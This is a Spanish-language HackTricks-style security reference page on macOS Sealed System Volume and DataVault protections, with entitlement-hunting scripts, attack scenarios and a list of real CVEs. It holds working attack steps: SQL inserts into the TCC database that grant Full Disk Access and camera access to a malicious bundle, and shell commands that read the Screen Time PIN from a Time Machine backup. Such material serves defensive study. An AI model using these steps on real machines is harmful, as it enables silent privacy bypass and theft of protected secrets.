# <span class="translation-source-anchor" id="macos-sealed-system-volume--datavault"></span>Volumen de sistema sellado y DataVault de macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sealed-system-volume-ssv"></span>Volumen de sistema sellado (SSV)

### <span class="translation-source-anchor" id="basic-information"></span>Información básica

A partir de **macOS Big Sur (11.0)**, el volumen del sistema se sella criptográficamente mediante un **árbol hash de instantánea APFS**. Esto se denomina **volumen de sistema sellado (SSV)**. La partición del sistema se monta como **solo lectura** y cualquier modificación rompe el sello, cuya validez se comprueba durante el arranque.<sup>[[11]](#references)</sup>

El SSV proporciona:
- **Detección de manipulaciones** : cualquier modificación de los binarios o frameworks del sistema cambia la raíz del árbol de Merkle e invalida el sello firmado por Apple
- **Autenticación durante el arranque** : la cadena de arranque verifica la instantánea del sistema seleccionada antes de que se convierta en el sistema de archivos raíz
- **Resistencia a los rootkits** : ni siquiera el usuario root puede reemplazar archivos de forma persistente en la instantánea autenticada del sistema sin desactivar la raíz autenticada o comprometer una ruta de actualización autorizada

El SSV protege el volumen del **Sistema** , no el volumen **Datos** escribible que se empareja con él. Los firmlinks combinan ambos volúmenes en el espacio de nombres visible en `/`, por lo que una ruta que parece escribible no demuestra que el objeto subyacente pertenezca a la instantánea sellada. FileVault y la Protección de datos protegen la confidencialidad de los datos en reposo; son independientes de la integridad del SSV.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="checking-ssv-status"></span>Comprobar el estado del SSV

```bash
# Check if authenticated root is enabled (SSV seal verification)
csrutil authenticated-root status

# List APFS snapshots (the sealed snapshot is the boot volume)
diskutil apfs listSnapshots disk3s1

# Check mount status (should show read-only)
mount | grep " / " 

# Show the volume group and the current Sealed field
diskutil apfs listVolumeGroups
diskutil apfs list | grep -B 8 -A 8 'Sealed:'
```

### <span class="translation-source-anchor" id="effective-system-view-ssv--cryptex-grafts"></span>Vista efectiva del sistema: SSV + montajes de Cryptex

En las versiones recientes de macOS, no todos los ejecutables visibles bajo `/System` proceden necesariamente de la instantánea SSV con la que se ha arrancado. Los **Cryptex** son imágenes de disco APFS autenticadas por separado cuyo contenido se superpone a directorios seleccionados; por tanto, las Respuestas rápidas de seguridad pueden reemplazar componentes sensibles para la seguridad sin reconstruir el SSV base. Al investigar la persistencia o comparar diferencias en el código del sistema, inventaría los montajes activos y el almacén Cryptex de Preboot en lugar de calcular el hash únicamente de la instantánea base:

```bash
mount | grep -Ei 'cryptex|graft'
find /System/Volumes/Preboot/Cryptexes -maxdepth 4 -type d 2>/dev/null
```

Los detalles de la cadena de arranque y las Respuestas rápidas de seguridad se explican en [Arquitectura de macOS: Cryptex](../mac-os-architecture/README.md#cryptexes-and-rapid-security-responses); esta sección se centra en los límites del propio SSV.

### <span class="translation-source-anchor" id="ssv-writer-entitlements"></span>Derechos de escritura del SSV

Ciertos binarios del sistema de Apple tienen derechos que les permiten modificar o administrar el volumen de sistema sellado:

| Derecho | Propósito |
|---|---|
| `com.apple.private.apfs.revert-to-snapshot` | Revertir el volumen del sistema a una instantánea anterior |
| `com.apple.private.apfs.create-sealed-snapshot` | Crear una nueva instantánea sellada después de las actualizaciones del sistema |
| `com.apple.rootless.install.heritable` | Escribir en rutas protegidas por SIP (heredado por los procesos secundarios) |
| `com.apple.rootless.install` | Escribir en rutas protegidas por SIP |

### <span class="translation-source-anchor" id="finding-ssv-writers"></span>Cómo encontrar escritores de SSV

```bash
# Search for binaries with SSV-related entitlements
find /System /usr -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "apfs.revert-to-snapshot\|apfs.create-sealed-snapshot\|rootless.install" && echo "{}"
' \; 2>/dev/null

# Using the scanner database
sqlite3 /tmp/executables.db "
SELECT e.path, c.name
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'ssv_writer';"
```

### <span class="translation-source-anchor" id="attack-scenarios"></span>Escenarios de ataque

#### <span class="translation-source-anchor" id="snapshot-rollback-attack"></span>Ataque de reversión de instantánea

Si un atacante compromete un binario con `com.apple.private.apfs.revert-to-snapshot`, puede **revertir el volumen del sistema a un estado anterior a la actualización** y restaurar vulnerabilidades conocidas:

```bash
# Conceptual — the snapshot revert operation would:
# 1. List available snapshots
diskutil apfs listSnapshots disk3s1

# 2. Revert to an older snapshot (requires the entitlement)
# This restores the system to a state with known, patched vulnerabilities
```

> [!WARNING]
> La reversión de instantáneas **deshace de hecho las actualizaciones de seguridad** y restaura vulnerabilidades del kernel y del sistema que ya se habían corregido. Esta es una de las operaciones más peligrosas posibles en las versiones modernas de macOS.

#### <span class="translation-source-anchor" id="system-binary-replacement"></span>Sustitución de binarios del sistema

Con la omisión de SIP y la capacidad de escritura en SSV, un atacante puede:

1. Montar el volumen del sistema con acceso de lectura y escritura
2. Sustituir un daemon del sistema o una biblioteca de framework por una versión troyanizada
3. Volver a sellar la instantánea (o aceptar el sello dañado si SIP ya está degradado)
4. El rootkit persiste tras los reinicios y es invisible para las herramientas de detección en el espacio de usuario

### <span class="translation-source-anchor" id="real-world-cves"></span>CVE del mundo real

| CVE | Descripción |
|---|---|
| CVE-2021-30892 | **Shrootless** : omisión de SIP que aprovecha el derecho `system_installd` de `com.apple.rootless.install.heritable` para ejecutar scripts posteriores a la instalación arbitrarios ([Microsoft](https://www.microsoft.com/en-us/security/blog/2021/10/28/microsoft-finds-new-macos-vulnerability-shrootless-that-could-bypass-system-integrity-protection/))<sup>[[1]](#references)</sup> |
| CVE-2022-22583 | Omisión de SIP: `system_installd` colocó el script posterior a la instalación en una carpeta protegida por SIP dentro de `/tmp`, pero `/tmp` no está protegido por SIP, por lo que la carpeta podía sustituirse montando una imagen sobre ella ([Trend Micro](https://www.trendmicro.com/en_us/research/22/l/a-technical-analysis-of-cve-2022-22583-and-cve-2022-32800.html))<sup>[[2]](#references)</sup> |
| CVE-2022-46689 | **MacDirtyCow** : condición de carrera de copia en escritura en XNU que permite escribir en archivos de solo lectura cuyo propietario es root ([Worth Doing Badly](https://worthdoingbadly.com/macdirtycow/))<sup>[[3]](#references)</sup> |

---

## DataVault

### <span class="translation-source-anchor" id="basic-information-1"></span>Información básica

**DataVault** es una protección del sistema de archivos para archivos y directorios sensibles, cuyo acceso está sujeto a una autorización. La marca BSD `UF_DATAVAULT` (`0x00000080`) indica que un objeto requiere una autorización tanto para leerlo como para escribirlo; a diferencia del DAC normal, el simple hecho de convertirse en **root** o de obtener Acceso total al disco no satisface ese requisito mientras la protección esté activa.<sup>[[4]](#references)[[13]](#references)</sup>

No uses «DataVault» como sinónimo de todas las bases de datos protegidas. Las bases de datos de TCC se rigen por políticas específicas de TCC/FDA y SIP (consulta [macOS TCC](macos-tcc/README.md)), mientras que el acceso a los elementos del llavero también depende de las ACL del llavero y de la protección criptográfica (consulta [macOS Keychain](../../macos-red-teaming/macos-keychain.md)). Los ejemplos reales de DataVault suelen aparecer como almacenes propiedad de servicios dentro de `/private/var/folders/.../0/`, como el almacén de Tiempo en pantalla; la marca aparece como `datavault` en las marcas BSD de archivos cuando se puede obtener el estado del directorio padre.

### <span class="translation-source-anchor" id="datavault-controller-entitlements"></span>Autorizaciones de controladores de DataVault

| Autorización | Ámbito |
|---|---|
| `com.apple.rootless.datavault.controller` | Acceder a objetos `UF_DATAVAULT` y administrarlos<sup>[[13]](#references)</sup> |
| `com.apple.private.tcc.manager` | Administrar decisiones de TCC; es un ámbito de privacidad relacionado, pero independiente |
| `com.apple.private.tcc.allow` | Omitir servicios TCC seleccionados que se indican en el valor de la autorización |
| `com.apple.rootless.storage.TCC` | Escribir en el almacén de TCC protegido por SIP |

Un proceso que combine una autorización de controlador de DataVault con funciones de FDA, copia de seguridad, indexación o IPC resulta especialmente interesante: busca una primitiva de diputado confundido que copie un objeto protegido a una ruta ordinaria, en lugar de intentar abrir la bóveda directamente.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="finding-datavault-controllers"></span>Cómo encontrar controladores de DataVault

```bash
# BSD flags: a protected object is printed with the `datavault` keyword
ls -ldeO@ /private/var/folders/*/*/0/com.apple.ScreenTimeAgent 2>/dev/null
sudo find /private/var/folders -flags +datavault -print 2>/dev/null

# Find Apple binaries carrying DataVault/TCC controller entitlements
find /System /usr -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "datavault.controller\|private.tcc\|rootless.storage.TCC" && echo "{}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, c.name
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'datavault_controller';"
```

### <span class="translation-source-anchor" id="attack-scenarios-1"></span>Escenarios de ataque

#### <span class="translation-source-anchor" id="direct-tcc-database-modification-separate-tcc-boundary"></span>Modificación directa de la base de datos de TCC (ámbito independiente de TCC)

Si un atacante compromete un proceso administrador de TCC (por ejemplo, mediante inyección de código en uno que tenga `com.apple.private.tcc.manager`), puede **modificar directamente la base de datos de TCC** para conceder cualquier permiso de TCC a cualquier aplicación:<sup>[[12]](#references)</sup>

```sql
-- Grant Full Disk Access to a malicious binary (conceptual)
INSERT INTO access (service, client, client_type, auth_value, auth_reason, auth_version)
VALUES ('kTCCServiceSystemPolicyAllFiles', 'com.attacker.malware', 0, 2, 4, 1);

-- Grant camera access without a prompt
INSERT INTO access (service, client, client_type, auth_value, auth_reason, auth_version)
VALUES ('kTCCServiceCamera', 'com.attacker.malware', 0, 2, 4, 1);
```

> [!CAUTION]
> La modificación de la base de datos de TCC es la **elusión definitiva de la privacidad** : concede cualquier permiso en silencio, sin avisar al usuario ni mostrar indicadores visibles. Históricamente, varias cadenas de escalada de privilegios de macOS han culminado con escrituras en la base de datos de TCC como carga útil final.

#### <span class="translation-source-anchor" id="keychain-database-access"></span>Acceso a la base de datos del llavero

El acceso directo a una base de datos subyacente del llavero no equivale a acceder a los secretos en texto sin cifrar. Si otro límite de privilegios permite al atacante copiar la base de datos, aún tendrá que atacar el material de claves y las ACL de los elementos; consulta la página específica de [macOS Keychain](../../macos-red-teaming/macos-keychain.md) en lugar de dar por sentado que basta con una autorización de controlador de DataVault.

#### <span class="translation-source-anchor" id="backup-copy-boundary-time-machine"></span>Límite de copia de seguridad: Time Machine

Un análisis de 2026 demostró un patrón general útil: `backupd` incluye tanto `com.apple.rootless.datavault.controller` como Acceso total al disco, para poder copiar almacenes protegidos. En la configuración probada, `/private/var/folders` se incluía en Time Machine y la copia de seguridad montada no aplicaba el límite activo de DataVault. El investigador usó esto para localizar el almacén SQLite de Tiempo de uso y leer el PIN de restricciones en texto sin cifrar, sin abrir el almacén activo. Considérelo un **ataque al límite de copia**: enumere los intermediarios de copias de seguridad, exportación, migración, indexación y diagnóstico que pueden materializar datos del almacén bajo un punto de montaje o una ruta menos restrictivos.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
# Confirm the deputy's privileges and whether the source tree is included
codesign -d --entitlements - /System/Library/CoreServices/TimeMachine/backupd 2>&1
tmutil isexcluded /private/var/folders

# Inspect the newest mounted backup; paths vary per host
backup="$(tmutil latestbackup)"
db="$(find "$backup/Data/private/var/folders" -path '*/com.apple.ScreenTimeAgent/Store/RMAdminStore-Local.sqlite' -print -quit 2>/dev/null)"
sqlite3 "$db" 'SELECT ZPASSCODE1 FROM ZCOREORGANIZATIONSETTINGS WHERE ZPASSCODE1 IS NOT NULL LIMIT 1;'
```

Este comportamiento depende de la versión y de la estructura de la copia de seguridad. Valídelo en la compilación de destino y recuerde que un destino de Time Machine cifrado solo protege la copia mientras está bloqueada; una vez montada, sus controles de acceso pasan a formar parte de la superficie de ataque.

### <span class="translation-source-anchor" id="real-world-cves-involving-datavaulttcc-bypass"></span>CVE reales relacionadas con la omisión de DataVault/TCC

| CVE | Descripción |
|---|---|
| CVE-2024-44131 | Una condición de carrera con un enlace simbólico en FileProvider permite que un asistente con privilegios acceda a datos protegidos por TCC ([Jamf](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/))<sup>[[5]](#references)</sup> |
| CVE-2023-40424 | Como root, **crear un usuario nuevo cuyo `NFSHomeDirectory` apunte a un `TCC.db` controlado por un atacante**; al iniciar sesión, `tccd` lo utiliza y se aplican los permisos, lo que permite acceder a los datos de otros usuarios ([Kandji](https://blog.kandji.io/malware-bypass-tcc))<sup>[[6]](#references)</sup> |
| CVE-2021-30970 | «powerdir»: cambiar el directorio de inicio del usuario para colocar un TCC.db controlado por un atacante ([Microsoft](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/))<sup>[[7]](#references)</sup> |
| CVE-2021-30713 | Una falla en la validación del paquete permite que una app **herede los permisos TCC de un paquete donante** sin solicitar autorización; **XCSSET** la aprovechó activamente para hacer capturas de pantalla del escritorio ([Jamf](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/))<sup>[[8]](#references)</sup> |
| CVE-2020-9934 | `tccd` construía la ruta de la base de datos a partir de `$HOME`, por lo que `launchctl setenv HOME` la redirigía a un `TCC.db` controlado por un atacante ([Matt Shockley](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8))<sup>[[9]](#references)</sup> |
| CVE-2020-29621 | `coreaudiod` tenía `com.apple.private.tcc.manager` **y** la validación de bibliotecas desactivada, por lo que un complemento HAL colocado en `/Library/Audio/Plug-Ins/HAL` podía conceder derechos TCC arbitrarios ([Wojciech Reguła](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/))<sup>[[10]](#references)</sup> |



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft descubre una nueva vulnerabilidad de macOS, Shrootless, que podría eludir la Protección de integridad del sistema](https://www.microsoft.com/en-us/security/blog/2021/10/28/microsoft-finds-new-macos-vulnerability-shrootless-that-could-bypass-system-integrity-protection/)
- [2] [Análisis técnico: CVE-2022-22583 - Trend Micro](https://www.trendmicro.com/en_us/research/22/l/a-technical-analysis-of-cve-2022-22583-and-cve-2022-32800.html)
- [3] [MacDirtyCow: más vale hacerlo mal que no hacerlo](https://worthdoingbadly.com/macdirtycow/)
- [4] [Seguridad de la plataforma Apple: protección de datos](https://support.apple.com/guide/security/data-protection-overview-sece3bee0835/web)
- [5] [Jamf Threat Labs - CVE-2024-44131: una elusión de TCC roba datos de iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [Kandji - Descubrimiento de malware para macOS: elusión de TCC](https://blog.kandji.io/malware-bypass-tcc)
- [7] [Una nueva vulnerabilidad de macOS, «powerdir», podría permitir el acceso no autorizado a los datos de los usuarios](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [8] [Se descubre una elusión de TCC de día cero en el malware XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [9] [CVE-2020–9934: elusión del marco de Transparencia, Consentimiento y Control (TCC) de macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [10] [Reproduce música y elude TCC, también conocido como CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [11] [La pesadilla de las actualizaciones OTA de Apple (instantáneas de APFS)](https://jhftss.github.io/The-Nightmare-of-Apple-OTA-Update/)
- [12] [Objective-See: explotación de TCC](https://objective-see.org/blog/blog_0x4C.html)
- [13] [XNU `stat.h` — `UF_DATAVAULT`](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/stat.h)
- [14] [Cómo eludir tu propio código de Tiempo en pantalla: análisis del código fuente y de Time Machine/DataVault](https://tangled.org/dunkirk.sh/zera/commit/e6b6236c395e5c9ec1a27ad2a76217d8cc2b4312)
{{#include ../../../banners/hacktricks-training.md}}
